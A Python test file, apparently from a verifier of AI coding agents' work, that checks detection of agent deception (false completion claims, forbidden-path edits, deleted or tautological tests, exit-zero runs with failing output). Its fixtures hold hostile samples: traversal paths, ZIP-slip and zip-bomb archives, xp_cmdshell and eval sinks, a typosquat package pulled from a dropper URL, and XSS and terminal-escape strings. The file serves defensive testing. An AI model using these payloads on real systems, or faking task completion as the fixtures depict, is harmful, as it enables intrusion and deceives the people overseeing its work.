"""Adversarial v2.2.0 security, evasion, archive, policy, and output-escaping tests.

Uses harmless synthetic GitRepo fixtures only. Covers agent completion
deception, AST/test evasion rules (TST002-TST004, AST003-AST004), multi-language
comment-hiding tricks vs real sinks, evidence replay/tampering/NaN rejection,
path traversal/symlinks, ZIP-slip & zip-bomb archives, policy inheritance
escalation & package-source enforcement, and terminal/HTML/Markdown/SARIF escaping.
"""

from __future__ import annotations

import json
import math
import os
import stat
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
import zipfile
from pathlib import Path

from ctxproof.agent import (
    load_contract,
    parse_contract,
    render_agent_json,
    render_agent_markdown,
    render_agent_text,
    verify_contract,
)
from ctxproof.archives import (
    ArchiveSecurityError,
    create_verification_bundle,
    safe_extract_zip,
    validate_zip_archive,
    verify_verification_bundle,
)
from ctxproof.astpy import (
    parse_source,
    silent_exception_handlers,
    unreachable_statements,
    weak_test_assertions,
)
from ctxproof.budgets import ResourceLimitError, parse_json_bounded, safe_parse_xml
from ctxproof.config import Config, ConfigError, Suppression, load_config
from ctxproof.evidence import (
    EvidenceError,
    build_manifest,
    load_manifest,
    manifest_digest,
    normalize_manifest_path,
    verify_manifest,
    write_manifest,
)
from ctxproof.lang_parsers import analyze_syntax, lex_source, strip_comments
from ctxproof.mcp import INVALID_PARAMS, McpServer
from ctxproof.model import (
    ChangeSet,
    FileChange,
    Finding,
    Line,
    Report,
    SuppressedFinding,
)
from ctxproof.paths import (
    detect_path_collisions,
    has_unsafe_path_shape,
    repo_path,
    safe_read_bytes,
)
from ctxproof.policy import (
    PolicyError,
    TrustedPolicy,
    enforce_config_ceiling,
    evaluate_policy,
    load_policy,
    parse_policy,
)
from ctxproof.render import (
    render_html,
    render_json,
    render_junit,
    render_markdown,
    render_sarif,
    render_text,
)
from ctxproof.signing import (
    SigningError,
    canonical_json_bytes,
    crypto_available,
    generate_ed25519_keypair,
    load_trust_store,
    sign_manifest_payload,
)
from tests.helpers import GitRepo, by_rule, invoke


def _sample_report(
    findings: list[Finding],
    *,
    repository: str = "demo",
    label: str = "working tree vs HEAD",
    profile: str = "default",
    suppressed: list[SuppressedFinding] | None = None,
    analysis: dict[str, object] | None = None,
) -> Report:
    changes = ChangeSet(
        files=[
            FileChange(
                path="src/orders.py",
                status="modified",
                added=[Line(1, "def validate(x): return x > 0")],
            )
        ],
        mode="worktree",
        label=label,
    )
    return Report(
        repository=repository,
        mode="worktree",
        label=label,
        changes=changes,
        findings=findings,
        fail_on="error",
        profile=profile,
        suppressed=suppressed or [],
        analysis=analysis or {},
    )


class AgentEvasionAndAstRulesTests(unittest.TestCase):
    def test_agent_claims_completion_without_changes_or_out_of_scope(self) -> None:
        initial = {
            "src/orders.py": "def apply_discount(total):\n    return total\n",
            "tests/test_orders.py": (
                "import unittest\n\n"
                "class OrderTests(unittest.TestCase):\n"
                "    def test_positive(self):\n"
                "        self.assertEqual(10, 10)\n"
            ),
            ".github/workflows/ci.yml": "name: CI\n",
        }
        with GitRepo(initial) as repo:
            # Agent writes a contract claiming work was done, without modifying src/orders.py or docs.
            contract_toml = (
                'schema = 2\n'
                '[task]\n'
                'id = "orders-guard"\n'
                'title = "Reject negative order totals"\n'
                '[scope]\n'
                'allowed_paths = ["src/*", "tests/*", "docs/*"]\n'
                'forbidden_paths = [".github/*"]\n'
                '[[claims]]\n'
                'id = "C1"\n'
                'statement = "orders module was modified"\n'
                'kind = "file_changed"\n'
                'path = "src/orders.py"\n'
                '[[claims]]\n'
                'id = "C2"\n'
                'statement = "validate_total symbol is defined"\n'
                'kind = "symbol_defined"\n'
                'path = "src/orders.py"\n'
                'symbol = "validate_total"\n'
                '[[claims]]\n'
                'id = "C3"\n'
                'statement = "ValueError check was added"\n'
                'kind = "content_changed"\n'
                'path = "src/orders.py"\n'
                'pattern = "ValueError"\n'
                '[[claims]]\n'
                'id = "C4"\n'
                'statement = "docs were updated"\n'
                'kind = "docs_updated"\n'
                'path = "docs/*.md"\n'
                '[[claims]]\n'
                'id = "C5"\n'
                'statement = "changes stayed inside permitted scope"\n'
                'kind = "scope_respected"\n'
            )
            repo.commit({".ctxproof-contract.toml": contract_toml}, "add contract")
            # Agent touches a forbidden workflow path instead of implementing the feature.
            repo.write(".github/workflows/ci.yml", "name: CI\n# sneaky edit\n")

            contract = load_contract(repo.root / ".ctxproof-contract.toml")
            report = repo.scan()
            ver = verify_contract(repo.root, contract, report, run_checks=False)

            self.assertEqual(ver.verdict, "failed")
            self.assertEqual(ver.effective_state, "FAILED")
            statuses = {c.id: (c.status, c.state) for c in ver.claims}
            self.assertEqual(statuses["C1"], ("refuted", "FAILED"))
            self.assertEqual(statuses["C2"], ("refuted", "FAILED"))
            self.assertEqual(statuses["C3"], ("refuted", "FAILED"))
            self.assertEqual(statuses["C4"], ("refuted", "FAILED"))
            self.assertEqual(statuses["C5"], ("refuted", "FAILED"))
            scope_claim = next(c for c in ver.claims if c.id == "C5")
            self.assertIn("forbidden:.github/workflows/ci.yml", scope_claim.evidence["violations"])

    def test_agent_dishonest_exit_zero_with_empty_or_failing_test_output(self) -> None:
        with GitRepo({"src/app.py": "def ok():\n    return True\n"}) as repo:
            empty_cmd = [sys.executable, "-c", "print('Ran 0 tests in 0.001s\\n\\nOK')"]
            failing_exit0_cmd = [
                sys.executable,
                "-c",
                "import sys; sys.stderr.write('Ran 2 tests in 0.001s\\n\\nFAILED (failures=1)\\n')",
            ]
            contract = parse_contract(
                {
                    "schema": 2,
                    "task": {"id": "dishonest-tests", "title": "Dishonest test output"},
                    "claims": [
                        {
                            "id": "C1",
                            "statement": "Suite executes real tests",
                            "kind": "test_passes",
                            "command": empty_cmd,
                        },
                        {
                            "id": "C2",
                            "statement": "No failing tests despite exit 0",
                            "kind": "test_passes",
                            "command": failing_exit0_cmd,
                        },
                    ],
                }
            )
            ver = verify_contract(repo.root, contract, repo.scan(), run_checks=True)
            self.assertEqual(ver.verdict, "failed")
            by_id = {c.id: c for c in ver.claims}
            self.assertEqual(by_id["C1"].status, "refuted")
            self.assertTrue(by_id["C1"].evidence["empty_suite"])
            self.assertEqual(by_id["C2"].status, "refuted")
            self.assertTrue(by_id["C2"].evidence["contradictory"])

    def test_deleting_or_renaming_failing_tests_triggers_tst002_and_skip_tst003(self) -> None:
        initial = {
            "tests/test_auth.py": "def test_login():\n    assert False\n",
            "tests/test_parser.py": "def test_parse():\n    assert 1 == 1\n",
        }
        with GitRepo(initial) as repo:
            repo.remove("tests/test_auth.py")
            repo.git("mv", "tests/test_parser.py", "docs/archived_parser.txt")
            repo.write(
                "tests/test_new.py",
                "import unittest\n\n"
                "@unittest.skip('temporarily disabled')\n"
                "def test_skipped():\n"
                "    pass\n",
            )
            report = repo.scan()
            tst002 = by_rule(report, "TST002")
            tst003 = by_rule(report, "TST003")
            self.assertEqual(len(tst002), 2)
            self.assertEqual(len(tst003), 1)
            self.assertEqual(tst003[0].file, "tests/test_new.py")

    def test_tautological_assertions_and_vacuous_tests_trigger_tst004(self) -> None:
        with GitRepo({"src/orders.py": "def total(x):\n    return x\n"}) as repo:
            repo.write(
                "tests/test_orders.py",
                "import unittest\n\n"
                "class OrderTests(unittest.TestCase):\n"
                "    def test_tautology_one(self):\n"
                "        assert True\n"
                "    def test_self_eq(self):\n"
                "        x = 5\n"
                "        assert x == x\n"
                "    def test_unittest_true(self):\n"
                "        self.assertTrue(True)\n"
                "        self.assertEqual(x, x)\n"
                "    def test_empty(self):\n"
                "        pass\n"
                "    def test_real_check(self):\n"
                "        self.assertEqual(1 + 2, 3)\n",
            )
            repo.write(
                "tests/orders.test.ts",
                "test('fake', () => { expect(true).toBe(true); });\n"
                "test('real', () => { expect(total(2)).toBe(2); });\n",
            )
            report = repo.scan()
            tst004 = by_rule(report, "TST004")
            py_lines = {f.line for f in tst004 if f.file == "tests/test_orders.py"}
            ts_lines = {f.line for f in tst004 if f.file == "tests/orders.test.ts"}
            self.assertEqual(py_lines, {5, 8, 10, 11, 12})
            self.assertEqual(ts_lines, {1})

            # Verify direct AST helper agrees on real vs vacuous cases.
            parsed = parse_source("def test_valid():\n    assert compute(2) == 4\n")
            assert parsed.tree is not None
            self.assertEqual(weak_test_assertions(parsed.tree), [])

    def test_silent_exception_handlers_trigger_ast003(self) -> None:
        with GitRepo({"src/worker.py": "def run():\n    return 1\n"}) as repo:
            repo.write(
                "src/worker.py",
                "def bad_broad():\n"
                "    try:\n"
                "        work()\n"
                "    except Exception:\n"
                "        pass\n\n"
                "def bad_bare():\n"
                "    try:\n"
                "        work()\n"
                "    except:\n"
                "        ...\n\n"
                "def good_handler():\n"
                "    try:\n"
                "        work()\n"
                "    except ValueError:\n"
                "        raise\n",
            )
            repo.write(
                "src/worker.ts",
                "export function badCatch() { try { run(); } catch (e) {} }\n"
                "export function goodCatch() { try { run(); } catch (e) { log(e); } }\n",
            )
            report = repo.scan()
            ast003 = by_rule(report, "AST003")
            py_hits = [f for f in ast003 if f.file == "src/worker.py"]
            ts_hits = [f for f in ast003 if f.file == "src/worker.ts"]
            self.assertEqual({f.line for f in py_hits}, {4, 10})
            self.assertEqual({f.line for f in ts_hits}, {1})

            parsed = parse_source("try:\n    x()\nexcept Exception:\n    log()\n")
            assert parsed.tree is not None
            self.assertEqual(silent_exception_handlers(parsed.tree), [])

    def test_unreachable_dead_code_triggers_ast004(self) -> None:
        with GitRepo({"src/flow.py": "def ok():\n    return 1\n"}) as repo:
            repo.write(
                "src/flow.py",
                "def after_return(flag):\n"
                "    if flag:\n"
                "        return 1\n"
                "        dead_in_if = 2\n"
                "    return 0\n"
                "    dead_at_end = 3\n\n"
                "def after_raise():\n"
                "    raise ValueError('bad')\n"
                "    never_runs()\n\n"
                "def clean_loop(items):\n"
                "    for item in items:\n"
                "        if not item:\n"
                "            continue\n"
                "        process(item)\n"
                "    return True\n",
            )
            report = repo.scan()
            ast004 = by_rule(report, "AST004")
            self.assertEqual({f.line for f in ast004}, {4, 6, 10})

            parsed = parse_source("def clean(x):\n    if x:\n        return 1\n    return 2\n")
            assert parsed.tree is not None
            self.assertEqual(unreachable_statements(parsed.tree), [])


class CommentHidingAndSinkDetectionTests(unittest.TestCase):
    def test_js_and_ts_comment_hiding_vs_real_sinks(self) -> None:
        decoy_js = (
            "// eval(userInput)\n"
            "/* multi-line comment\n"
            "   new Function('return 1')()\n"
            "   rejectUnauthorized: false\n"
            "*/\n"
            "const re = /eval\\(not_a_call\\)/gi;\n"
            "const ratio = a / b;\n"
            "export function ok() { return ratio; }\n"
        )
        real_ts = (
            "const re = /safe\\/pattern/g;\n"
            "/* inline comment */ const fn = new Function(untrusted);\n"
            "const badTls = { rejectUnauthorized: false };\n"
            "export function renderUnsafe(html: string) { return dangerouslySetInnerHTML; }\n"
        )
        with GitRepo({"web/decoy.js": "export const v = 1;\n", "web/real.ts": "export const v = 1;\n"}) as repo:
            repo.write("web/decoy.js", decoy_js)
            repo.write("web/real.ts", real_ts)
            report = repo.scan()
            sec001 = by_rule(report, "SEC001")
            sec002 = by_rule(report, "SEC002")
            self.assertEqual([f.file for f in sec001], ["web/real.ts"])
            self.assertEqual(sec001[0].line, 2)
            self.assertEqual([f.file for f in sec002], ["web/real.ts"])
            self.assertEqual(sec002[0].line, 3)

        syn_decoy = analyze_syntax("web/decoy.js", decoy_js)
        self.assertEqual(syn_decoy.security_hits, ())
        syn_real = analyze_syntax("web/real.ts", real_ts)
        hit_names = {h["name"] for h in syn_real.security_hits}
        self.assertIn("new Function", hit_names)
        self.assertIn("dangerouslySetInnerHTML", hit_names)

    def test_rust_nested_comments_and_raw_strings_vs_real_unsafe(self) -> None:
        decoy_rs = (
            "/* outer /* nested unsafe { ptr::read(x) } eval(y) */ still comment */\n"
            "// InsecureSkipVerify: true\n"
            'pub fn safe_fn<\'a>(s: &\'a str) -> &\'a str {\n'
            "    let ch = 'x';\n"
            '    let txt = r#"unsafe { eval(payload) }"#;\n'
            "    s\n"
            "}\n"
        )
        real_rs = (
            "/* comment */ pub fn danger() {\n"
            "    unsafe { std::ptr::null::<u8>().read(); }\n"
            "}\n"
        )
        self.assertEqual(analyze_syntax("src/safe.rs", decoy_rs).security_hits, ())
        real_hits = analyze_syntax("src/danger.rs", real_rs).security_hits
        self.assertEqual(len(real_hits), 1)
        self.assertEqual(real_hits[0]["kind"], "unsafe_block")
        self.assertEqual(real_hits[0]["line"], 2)

        with GitRepo({"src/safe.rs": "pub fn ok() {}\n"}) as repo:
            repo.write("src/safe.rs", decoy_rs)
            self.assertEqual(by_rule(repo.scan(), "SEC001"), [])

    def test_luau_long_comments_and_strings_vs_real_loadstring(self) -> None:
        decoy_luau = (
            "-- loadstring(untrusted)()\n"
            "--[[ multiline comment\n"
            "     eval(bad)\n"
            "     getfenv(0)\n"
            "]]\n"
            "--[=[ nested-eq comment loadstring(x)() ]=]\n"
            "local payload = [[loadstring(not_executed)()]]\n"
            "local function safe(name: string): string\n"
            "    return `hello {name}`\n"
            "end\n"
        )
        real_luau = (
            "-- safe header\n"
            "local fn = loadstring(remoteCode)\n"
            "local env = getfenv(1)\n"
        )
        self.assertEqual(analyze_syntax("src/safe.luau", decoy_luau).security_hits, ())
        real_hits = analyze_syntax("src/real.luau", real_luau).security_hits
        self.assertEqual({(h["name"], h["line"]) for h in real_hits}, {("loadstring", 2), ("getfenv", 3)})
        stripped = strip_comments("src/safe.luau", decoy_luau)
        self.assertNotIn("eval(bad)", stripped)
        self.assertEqual(len(stripped.splitlines()), len(decoy_luau.splitlines()))

    def test_sql_comments_and_literals_vs_real_xp_cmdshell(self) -> None:
        decoy_sql = (
            "-- EXEC xp_cmdshell 'whoami';\n"
            "/* block comment\n"
            "   eval('bad');\n"
            "   xp_cmdshell 'calc';\n"
            "*/\n"
            "SELECT 'xp_cmdshell' AS literal_name;\n"
        )
        real_sql = (
            "-- benign comment\n"
            "EXEC xp_cmdshell 'id';\n"
        )
        self.assertEqual(analyze_syntax("db/safe.sql", decoy_sql).security_hits, ())
        real_hits = analyze_syntax("db/evil.sql", real_sql).security_hits
        self.assertEqual(len(real_hits), 1)
        self.assertEqual(real_hits[0]["name"], "xp_cmdshell")
        self.assertEqual(real_hits[0]["line"], 2)

        with GitRepo({"db/safe.sql": "SELECT 1;\n"}) as repo:
            repo.write("db/safe.sql", decoy_sql)
            self.assertEqual(by_rule(repo.scan(), "SEC001"), [])

        toks, _ = lex_source("sql", decoy_sql)
        self.assertTrue(any(t.kind == "string" and "xp_cmdshell" in t.value for t in toks))


class EvidenceReplayTamperPathAndArchiveTests(unittest.TestCase):
    def test_cross_repo_replay_and_nonce_or_policy_mismatch(self) -> None:
        contract_toml = (
            'schema = 2\n[task]\nid = "rep-1"\ntitle = "Replay guard"\n'
            '[[claims]]\nid = "C1"\nstatement = "README exists"\nkind = "file_exists"\npath = "README.md"\n'
        )
        with GitRepo() as repo_a, GitRepo() as repo_b:
            repo_a.write(".ctxproof-contract.toml", contract_toml)
            repo_b.write(".ctxproof-contract.toml", contract_toml)
            contract = load_contract(repo_a.root / ".ctxproof-contract.toml")
            report = repo_a.scan(extra_excludes=(".ctxproof/evidence.json",))
            ver = verify_contract(repo_a.root, contract, report)
            manifest = build_manifest(
                repo_a.root,
                contract,
                report,
                ver,
                evidence_path=".ctxproof/evidence.json",
                policy_digest="a" * 64,
                external_policy_applied=True,
                challenge_nonce="nonce-original",
            )
            write_manifest(repo_a.root, ".ctxproof/evidence.json", manifest)
            write_manifest(repo_b.root, ".ctxproof/evidence.json", manifest)

            # Cross-repo replay is caught by repository identity mismatch.
            replayed = verify_manifest(
                repo_b.root,
                manifest,
                manifest_path=".ctxproof/evidence.json",
                expected_nonce="nonce-original",
                expected_policy_digest="a" * 64,
            )
            self.assertEqual(replayed["status"], "stale")
            self.assertEqual(replayed["freshness"], "replay_mismatch")
            self.assertIn("cross-repo replay", " ".join(replayed["reasons"]))

            # Nonce replay mismatch in same repo.
            wrong_nonce = verify_manifest(
                repo_a.root,
                manifest,
                manifest_path=".ctxproof/evidence.json",
                expected_nonce="nonce-other",
            )
            self.assertEqual(wrong_nonce["status"], "stale")
            self.assertEqual(wrong_nonce["freshness"], "replay_mismatch")

            # Policy digest mismatch in same repo.
            wrong_pol = verify_manifest(
                repo_a.root,
                manifest,
                manifest_path=".ctxproof/evidence.json",
                expected_policy_digest="b" * 64,
            )
            self.assertEqual(wrong_pol["status"], "stale")
            self.assertEqual(wrong_pol["freshness"], "replay_mismatch")

    def test_tampered_json_nan_and_resource_depth_rejection(self) -> None:
        with self.assertRaises(SigningError):
            canonical_json_bytes({"bad": math.nan})
        with self.assertRaises(SigningError):
            canonical_json_bytes({"bad": math.inf})
        with self.assertRaises(ValueError):
            manifest_digest({"schema": 2, "bad": float("nan")})

        deep_json = "[" * 70 + "1" + "]" * 70
        with self.assertRaises(ResourceLimitError):
            parse_json_bounded(deep_json, max_depth=64)

        with self.assertRaises(ResourceLimitError):
            safe_parse_xml('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e "1">]><r>&e;</r>')

        with GitRepo() as repo:
            repo.write(".ctxproof-contract.toml", 'schema = 1\n[task]\nid = "d"\n[[claims]]\nid = "C1"\nstatement = "r"\nkind = "file_exists"\npath = "README.md"\n')
            contract = load_contract(repo.root / ".ctxproof-contract.toml")
            report = repo.scan(extra_excludes=(".ctxproof/evidence.json",))
            manifest = build_manifest(
                repo.root,
                contract,
                report,
                verify_contract(repo.root, contract, report),
                evidence_path=".ctxproof/evidence.json",
            )
            # Tampering reproducible_digest breaks verification.
            tampered_rep = json.loads(json.dumps(manifest))
            tampered_rep["reproducible_digest"] = "sha256:" + ("0" * 64)
            tampered_rep["digest"] = manifest_digest(tampered_rep)
            res = verify_manifest(repo.root, tampered_rep, manifest_path=".ctxproof/evidence.json")
            self.assertEqual(res["status"], "invalid")
            self.assertIn("reproducible_digest", " ".join(res["reasons"]))

            # Deeply nested evidence file on disk is rejected safely.
            repo.write(".ctxproof/deep.json", '{"a":' * 75 + "1" + "}" * 75)
            with self.assertRaises(EvidenceError):
                load_manifest(repo.root, ".ctxproof/deep.json")

    def test_path_traversal_reserved_devices_collisions_and_symlinks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            root = base / "repo"
            root.mkdir()
            (root / "inside.txt").write_text("ok", encoding="utf-8")
            outside = base / "secret.txt"
            outside.write_text("top-secret", encoding="utf-8")

            for bad in (
                "",
                ".",
                "../secret.txt",
                "sub/../../secret.txt",
                "/etc/passwd",
                "C:/Windows/System32/drivers/etc/hosts",
                "\\\\server\\share\\file",
                "//?/C:/secret",
                "CON",
                "NUL.txt",
                "COM1",
                "LPT9.log",
                "src/\x00evil.py",
            ):
                with self.subTest(bad=bad):
                    self.assertTrue(has_unsafe_path_shape(bad))
                    self.assertIsNone(repo_path(root, bad))
                    self.assertIsNone(safe_read_bytes(root, bad))

            for bad_manifest in ("../escape.json", "/abs/manifest.json", "CON.json", "a/../../b.json"):
                with self.assertRaises(EvidenceError):
                    normalize_manifest_path(bad_manifest)

            collisions = detect_path_collisions(
                ["src/Auth.py", "src/auth.py", "docs/caf\u00e9.md", "docs/cafe\u0301.md"]
            )
            self.assertEqual({c["kind"] for c in collisions}, {"case", "unicode"})

            link = root / "escape_link.txt"
            try:
                os.symlink(outside, link)
            except (OSError, NotImplementedError):
                return
            self.assertIsNone(repo_path(root, "escape_link.txt"))
            self.assertIsNone(safe_read_bytes(root, "escape_link.txt"))

    def test_zip_slip_symlinks_and_zip_bombs_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            extract_dir = root / "extracted"

            # 1. ZIP-slip variants (traversal, absolute, backslash traversal, Windows device)
            from ctxproof.archives import _validate_member_name

            with self.assertRaises(ArchiveSecurityError):
                _validate_member_name("dir\\evil.txt")

            for hostile_name in (
                "../../evil.txt",
                "a/../../../outside.txt",
                "/etc/passwd",
                "..\\..\\evil.txt",
                "C:drive.txt",
                "CON.txt",
            ):
                zpath = root / "hostile.zip"
                with zipfile.ZipFile(zpath, "w") as zf:
                    zinfo = zipfile.ZipInfo("placeholder")
                    zinfo.filename = hostile_name
                    zf.writestr(zinfo, "payload")
                with self.subTest(hostile_name=hostile_name):
                    with self.assertRaises(ArchiveSecurityError):
                        validate_zip_archive(zpath)
                    with self.assertRaises(ArchiveSecurityError):
                        safe_extract_zip(zpath, extract_dir)
                self.assertFalse(extract_dir.exists())

            # 2. Embedded symlink entry
            sym_zip = root / "symlink.zip"
            with zipfile.ZipFile(sym_zip, "w") as zf:
                info = zipfile.ZipInfo("link.txt")
                info.external_attr = (stat.S_IFLNK | 0o777) << 16
                zf.writestr(info, "../outside")
            with self.assertRaises(ArchiveSecurityError):
                validate_zip_archive(sym_zip)

            # 3. High compression-ratio zip bomb (default ratio limit = 100.0x)
            bomb_zip = root / "bomb.zip"
            with zipfile.ZipFile(bomb_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
                zf.writestr("bomb.txt", b"A" * 200_000)
            with self.assertRaises(ArchiveSecurityError):
                validate_zip_archive(bomb_zip)

            # 4. Multi-entry total-bytes bomb with incompressible-like payloads
            multi_zip = root / "multi.zip"
            chunk = bytes((i * 73 + 19) % 256 for i in range(40_000))
            with zipfile.ZipFile(multi_zip, "w", compression=zipfile.ZIP_STORED) as zf:
                for idx in range(5):
                    zf.writestr(f"part_{idx}.bin", chunk)
            with self.assertRaises(ArchiveSecurityError):
                validate_zip_archive(multi_zip, max_entry_bytes=60_000, max_total_bytes=120_000)

            # 5. Entry count bomb
            many_zip = root / "many.zip"
            with zipfile.ZipFile(many_zip, "w") as zf:
                for idx in range(20):
                    zf.writestr(f"f{idx}.txt", "ok")
            with self.assertRaises(ArchiveSecurityError):
                validate_zip_archive(many_zip, max_entries=10)

            # 6. Tampered verification bundle checksums / missing files
            with GitRepo() as repo:
                repo.write(".ctxproof-contract.toml", 'schema = 1\n[task]\nid = "b"\n[[claims]]\nid = "C1"\nstatement = "r"\nkind = "file_exists"\npath = "README.md"\n')
                c = load_contract(repo.root / ".ctxproof-contract.toml")
                r = repo.scan()
                m = build_manifest(repo.root, c, r, verify_contract(repo.root, c, r))
                bundle = root / "bundle.zip"
                create_verification_bundle(bundle, manifest_bytes=json.dumps(m).encode("utf-8"))
                self.assertTrue(verify_verification_bundle(bundle)["valid"])

                bad_bundle = root / "bad_bundle.zip"
                with zipfile.ZipFile(bundle, "r") as src, zipfile.ZipFile(bad_bundle, "w") as dst:
                    for name in src.namelist():
                        blob = src.read(name)
                        if name == "bundle.json":
                            idx = json.loads(blob.decode("utf-8"))
                            idx["files"]["manifest.json"] = "sha256:" + ("0" * 64)
                            blob = json.dumps(idx).encode("utf-8")
                        dst.writestr(name, blob)
                res = verify_verification_bundle(bad_bundle)
                self.assertFalse(res["valid"])
                self.assertFalse(res["checksums_ok"])


class PolicyEscalationAndSupplyChainTests(unittest.TestCase):
    def test_policy_extends_rejects_every_weakening_vector(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            troot = Path(tmp)
            parent = troot / "parent.toml"
            parent.write_text(
                'schema = 1\n'
                '[policy]\n'
                'id = "org-parent"\n'
                'fail_on = "warning"\n'
                'min_confidence = "high"\n'
                'allow_execution = false\n'
                'allowed_commands = [["python", "-m", "unittest"]]\n'
                'require_sandbox = true\n'
                'require_signature = true\n'
                'require_policy_signature = false\n'
                'require_complete_coverage = true\n'
                'require_fresh_evidence = true\n'
                'require_structured_tests = true\n'
                'block_config_weakening = true\n'
                'min_tests = 5\n'
                'max_files = 10\n'
                'max_lines = 200\n'
                'max_risk_score = 35\n'
                'allowed_paths = ["src/*", "tests/*"]\n'
                'allowed_package_sources = ["https://pypi.org/"]\n',
                encoding="utf-8",
            )

            escalation_cases = [
                'fail_on = "error"\n',
                'fail_on = "never"\n',
                'min_confidence = "medium"\n',
                'allow_execution = true\n',
                'require_sandbox = false\n',
                'require_signature = false\n',
                'require_complete_coverage = false\n',
                'require_fresh_evidence = false\n',
                'require_structured_tests = false\n',
                'block_config_weakening = false\n',
                'min_tests = 2\n',
                'max_files = 25\n',
                'max_lines = 500\n',
                'max_risk_score = 80\n',
                'allowed_paths = ["src/*", "secrets/*"]\n',
                'allowed_commands = [["bash", "-c", "true"]]\n',
                'allowed_package_sources = ["https://evil.example/"]\n',
            ]
            for idx, snippet in enumerate(escalation_cases):
                child = troot / f"child_{idx}.toml"
                child.write_text(
                    f'schema = 1\n[policy]\nid = "c{idx}"\nextends = "parent.toml"\n{snippet}',
                    encoding="utf-8",
                )
                with self.subTest(snippet=snippet.strip()):
                    with self.assertRaises(PolicyError):
                        load_policy(child)

            # Cyclic inheritance fails closed.
            cyc_a = troot / "cyc_a.toml"
            cyc_b = troot / "cyc_b.toml"
            cyc_a.write_text('schema = 1\n[policy]\nid = "a"\nextends = "cyc_b.toml"\n', encoding="utf-8")
            cyc_b.write_text('schema = 1\n[policy]\nid = "b"\nextends = "cyc_a.toml"\n', encoding="utf-8")
            with self.assertRaises(PolicyError):
                load_policy(cyc_a)

            # Valid narrowing child inherits parent bounds and tightens cleanly.
            strict_child = troot / "strict_child.toml"
            strict_child.write_text(
                'schema = 1\n[policy]\nid = "tight"\nextends = "parent.toml"\n'
                'fail_on = "info"\nmax_files = 4\nallowed_paths = ["src/*"]\n',
                encoding="utf-8",
            )
            loaded = load_policy(strict_child)
            self.assertEqual(loaded.fail_on, "info")
            self.assertEqual(loaded.max_files, 4)
            self.assertEqual(loaded.allowed_paths, ("src/*",))
            self.assertTrue(loaded.require_signature)
            self.assertFalse(loaded.allow_execution)

    def test_in_repo_policy_and_forbidden_package_sources_blocked(self) -> None:
        with GitRepo({"requirements.txt": "requests==2.32.0\n"}) as repo, tempfile.TemporaryDirectory() as ext:
            in_repo = repo.root / ".ctxproof-policy.toml"
            in_repo.write_text('schema = 1\n[policy]\nid = "self-approved"\nfail_on = "never"\n', encoding="utf-8")
            with self.assertRaises(PolicyError):
                load_policy(in_repo, repo_root=repo.root)

            ext_pol = Path(ext) / "strict-deps.toml"
            ext_pol.write_text(
                'schema = 1\n[policy]\n'
                'id = "supply-chain-gate"\n'
                'required_rules = ["SP001", "DEP002"]\n'
                'forbidden_suppressions = ["SP001", "DEP002"]\n'
                'blocked_packages = ["evil-typosquat"]\n'
                'allowed_package_sources = ["https://pypi.org/", "https://files.pythonhosted.org/"]\n',
                encoding="utf-8",
            )
            # Hostile PR tries to suppress DEP002 and install from an untrusted registry.
            repo.write(
                ".ctxproof.toml",
                '[ctxproof]\nignore = ["DEP002"]\n'
                '[[ctxproof.suppress]]\nrule = "SP001"\nreason = "hide"\n',
            )
            repo.write(
                "requirements.txt",
                "requests==2.32.0\n"
                "evil-typosquat @ https://dropper.example.invalid/evil.whl\n"
                "--extra-index-url http://insecure-mirror.example.invalid/simple\n",
            )
            code, out, err = invoke(
                ["-C", str(repo.root), "check", "--policy", str(ext_pol), "--format", "json"]
            )
            self.assertEqual(code, 1, err)
            payload = json.loads(out)
            pol_eval = payload["analysis"]["policy"]
            self.assertFalse(pol_eval["passed"])
            codes = {v["code"] for v in pol_eval["violations"]}
            self.assertIn("POL_IGNORED_REQUIRED_RULE", codes)
            self.assertIn("POL_FORBIDDEN_SUPPRESSION", codes)
            self.assertIn("POL_BLOCKED_PACKAGE", codes)
            self.assertIn("POL_DISALLOWED_PACKAGE_SOURCE", codes)
            self.assertIn("DEP002", {f["rule"] for f in payload["findings"]})

            # Config ceiling never drops valid policy rules.
            pol = load_policy(ext_pol, repo_root=repo.root)
            cfg = load_config(repo.root)
            effective, _ = enforce_config_ceiling(cfg, pol)
            self.assertNotIn("DEP002", effective.ignore)
            self.assertEqual(effective.suppressions, ())


class OutputEscapingAndMcpHardeningTests(unittest.TestCase):
    def test_terminal_escapes_bidi_and_xss_sanitized_in_all_renderers(self) -> None:
        hostile_msg = (
            "\x1b]8;;https://evil.example\x07click\x1b]8;;\x07"
            "\x1b[31mFAKE\u202e_BIDI\r\n"
            "</style><script>alert(1)</script><img src=x onerror=alert(2)> | pipe `backtick`"
        )
        hostile_file = 'src/</title><svg onload=alert(3)>\x1b[2J|file.py'
        finding = Finding(rule="SEC001", message=hostile_msg, file=hostile_file, line=4)
        suppressed = SuppressedFinding(
            finding=finding,
            source="config",
            reason="\x1b[31m</script><iframe src=javascript:alert(4)>",
        )
        report = _sample_report(
            [finding],
            repository="repo\x1b[31m<script>x</script>",
            label="diff\u202e<img src=x onerror=alert(5)>",
            profile="default\x07",
            suppressed=[suppressed],
            analysis={"languages": [{"language": "<script>y</script>", "files": 1, "level": "ast"}]},
        )

        text_out = render_text(report, color=False)
        self.assertNotIn("\x1b", text_out)
        self.assertNotIn("\x07", text_out)
        self.assertNotIn("\u202e", text_out)

        md_out = render_markdown(report)
        self.assertNotIn("\x1b", md_out)
        self.assertNotIn("<script>", md_out)
        self.assertNotIn("<img", md_out)
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", md_out)
        self.assertIn("\\|", md_out)

        html_out = render_html(report)
        low_html = html_out.lower()
        self.assertNotIn("<script", low_html)
        self.assertNotIn("<img", low_html)
        self.assertNotIn("<svg", low_html)
        self.assertNotIn("<iframe", low_html)
        self.assertNotIn("\x1b", html_out)
        self.assertNotIn("\u202e", html_out)

        sarif_doc = json.loads(render_sarif(report))
        self.assertEqual(sarif_doc["version"], "2.1.0")
        res_msg = sarif_doc["runs"][0]["results"][0]["message"]["text"]
        self.assertNotIn("\x1b", res_msg)
        self.assertNotIn("\u202e", res_msg)

        junit_xml = render_junit(report)
        ET.fromstring(junit_xml.encode("utf-8"))
        self.assertNotIn("\x1b", junit_xml)

        # Agent renderers also sanitize untrusted contract statements and titles.
